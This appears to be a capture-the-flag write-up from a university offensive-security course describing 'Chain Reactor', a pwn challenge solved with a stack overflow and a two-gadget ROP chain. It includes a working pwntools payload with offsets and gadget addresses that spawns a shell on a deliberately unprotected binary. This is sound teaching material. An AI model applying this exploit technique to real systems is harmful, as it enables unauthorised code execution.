# Chain Reactor

**Category:** pwn / 2-register ROP chain, gadget from a weird function · **Course:** Offensive Security (PoliTo)

## Challenge

`win(code1, code2)` checks two 64-bit activation codes before syscalling `execve("/bin/sh")` directly. The `pop rdi` / `pop rsi` gadget pair here is smuggled inside a function named `_fini_array_entry` rather than dedicated helper functions — same technique, disguised source.

## Exploitation

1. Pad to the return address (**72 bytes**).
2. Chain: `ret` (alignment) → `pop rdi; ret` + `0xc0ffee` → `pop rsi; ret` + `0xbadc0de` → `win`.

As in `solve.py`:

```python
offset_rip   = 72
code1, code2 = 0xc0ffee, 0xbadc0de

pop_rdi   = 0x000000000040121f        # gadgets hand-located inside _fini_array_entry
pop_rsi   = 0x0000000000401221
ret_align = 0x000000000040101a        # bare `ret`, for 16-byte stack alignment

payload = flat(
    b"A" * offset_rip,
    p64(ret_align),
    p64(pop_rdi), p64(code1),
    p64(pop_rsi), p64(code2),
    p64(elf.sym.win),
)
```

## Files

- `main.c` — challenge source
- `Makefile` — build recipe (`-fno-stack-protector -no-pie`: no canary, fixed load address)
- `chain_reactor` — compiled challenge binary
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
